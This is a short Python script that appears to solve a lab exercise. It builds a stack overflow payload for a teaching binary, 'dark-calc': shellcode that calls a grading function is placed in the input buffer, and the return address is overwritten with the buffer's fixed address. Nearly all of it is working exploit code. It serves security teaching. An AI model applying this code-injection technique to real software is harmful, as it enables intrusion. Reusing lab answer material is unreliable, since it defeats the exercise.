#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc (execute code on the stack).

dark-calc maps a fixed RWX stack and runs main on it, so the address of
input()'s buffer is stable.  Put a tiny shellcode in the buffer and overwrite
the return address with the buffer address.

shellcode:
    mov edi, 4              ; grade = 4
    mov eax, 0x401a87       ; grade_eval
    call rax
    jmp $                   ; spin after printing
"""
import sys
from struct import pack


def p64(value):
    return pack("<Q", value)


GRADE_EVAL = 0x401A87
STACK_BUF = 0x721000800FD0

shellcode = bytes.fromhex("bf04000000" "b8871a4000" "ffd0" "ebfe")
shellcode = shellcode.ljust(16, b"\x90")

payload = shellcode
payload += b"B" * 8
payload += p64(STACK_BUF)
payload += b"\n"

sys.stdout.buffer.write(payload)
